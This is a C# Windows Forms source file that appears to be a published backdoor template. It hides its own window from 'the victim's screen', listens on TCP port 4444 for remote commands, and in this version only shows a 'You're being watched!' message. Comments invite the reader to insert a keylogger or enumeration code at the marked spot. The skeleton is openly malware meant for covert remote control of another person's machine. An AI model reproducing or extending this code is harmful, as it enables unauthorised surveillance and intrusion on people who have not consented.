using System;
using System.Collections.Generic;
using System.ComponentModel;
using System.Data;
using System.Drawing;
using System.IO;
using System.Linq;
using System.Net.Sockets;
using System.Text;
using System.Threading.Tasks;
using System.Windows.Forms;

namespace Hello
{
    public partial class Form1 : Form
    {
        public Form1()
        {
            InitializeComponent();
        }

        private void Form1_Load(object sender, EventArgs e)
        {
            
        }

        private void Form1_Shown(object sender, EventArgs e)
        {
            this.Hide(); //This is to hide the process from appearing on the victim's screen

            TcpListener tcpListner = new TcpListener(System.Net.IPAddress.Any, 4444); //My PC acts as the server
            //This server has to listen somewehre, so I have chosen the port 4444. IPAddress.Any represents 0.0.0.0 (All IPs of this Server)

            tcpListner.Start(); //Begin Listening.
            Socket socketForListner = tcpListner.AcceptSocket(); //We need a socket. Soc is the endpoint of comm b/w 2 PC's.
            NetworkStream netStream = new NetworkStream(socketForListner); //Stream to help data flow into.
            StreamReader reader = new StreamReader(netStream); //Collect the data in & begin reading line by line. 

            String line;
            while ((line = reader.ReadLine()) != null)
            {
                if (line.LastIndexOf("m") >= 0)//Place any condition
                {
                    MessageBox.Show("You're being watched!");
                }
            }
            

            //In the above section you can script a keylogger or any enumeration. I've utilized a safe working code for publication purposes.
            reader.Close();
            netStream.Close();
            socketForListner.Close();
            System.Environment.Exit(0); //Final Exit of whole prog.

        }
    }
}
